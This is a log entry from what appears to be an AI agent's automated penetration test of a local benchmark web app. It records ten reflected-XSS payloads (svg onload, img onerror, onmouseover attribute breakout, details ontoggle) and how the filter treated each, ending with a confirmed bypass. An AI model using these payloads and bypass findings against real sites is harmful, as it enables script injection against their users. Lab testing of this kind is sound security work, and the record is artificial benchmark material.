# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-101647_pid1412471/aispace/1_session_20261206_0bc60/task_plan-task4bf59dbf-019a-48af-9936-9441511da6f5_目标侦察与攻击面枚举/tool_calls/7_do_http_request_probe_filter_boundary/result.json","evidence_content":"主体: http://127.0.0.1:33078/page?name=。动作: 10 组单变量 payload 批量注入。观测（回显均位于 value=\"...\" 属性）: 1) \"\u003e\u003csvg/onload=alert(1)\u003e → value=\"\"\u003e\u003csvg/onload=alert(1)\u003e\" (200)；2) \"\u003e\u003cscript\u003ealert(1)\u003c/script\u003e → 整个 \u003cscript\u003e...\u003c/script\u003e 被剥除，仅剩 value=\"\"\u003e\" (200)；3) \"\u003e\u003cimg src=x onerror=alert(1)\u003e → 原样保留 (200)；4) \" onmouseover=\"alert(1) → value=\"\" onmouseover=\"alert(1)\"\u003e 原样保留 (200)，事件处理器可注入；5) 反引号 alert`1` → 500；6) confirm(1) → 原样；7) \u003csvg/OnLoad= → 原样；8) '\u003e\u003csvg/onload=alert(1)\u003e → 单引号被剥除，剩 \u003e\u003csvg/onload=alert(1)\u003e；9) iframe src=javascript: → 500；10) \u003cdetails open ontoggle=alert(1)\u003e → 原样保留。控制含义: 过滤器仅剥除单引号 '、XSS 关键字与 \u003cscript\u003e 标签块，双引号闭合 + 标签/事件注入完全可行；可用 \" onmouseover=\"...\" 或 \"\u003e\u003csvg/onload=...\u003e 执行任意 JS。artifact: result.json","identifier":"filter_boundary_confirmed","state_delta":"{\"nodes\":[{\"id\":\"param:http://127.0.0.1:33078/page?name\",\"type\":\"vulnerability\",\"attributes\":{\"type\":\"reflected_xss\",\"context\":\"double-quoted attribute value\",\"bypass\":\"\\\\\\\" onmouseover=\\\\\\\" or \\\\\\\"\u003e\u003csvg/onload=\",\"filter_strips\":\"single quote, XSS keyword, \u003cscript\u003e block\",\"status\":\"confirmed_reflection\"}}],\"edges\":[{\"from\":\"target:http://127.0.0.1:33078\",\"type\":\"has_vulnerability\",\"to\":\"param:http://127.0.0.1:33078/page?name\"}]}","tool_call_id":"call_00_dlufu9i3uxxe5vol9nmcnrlf","tool_name":"do_http_request"}
```

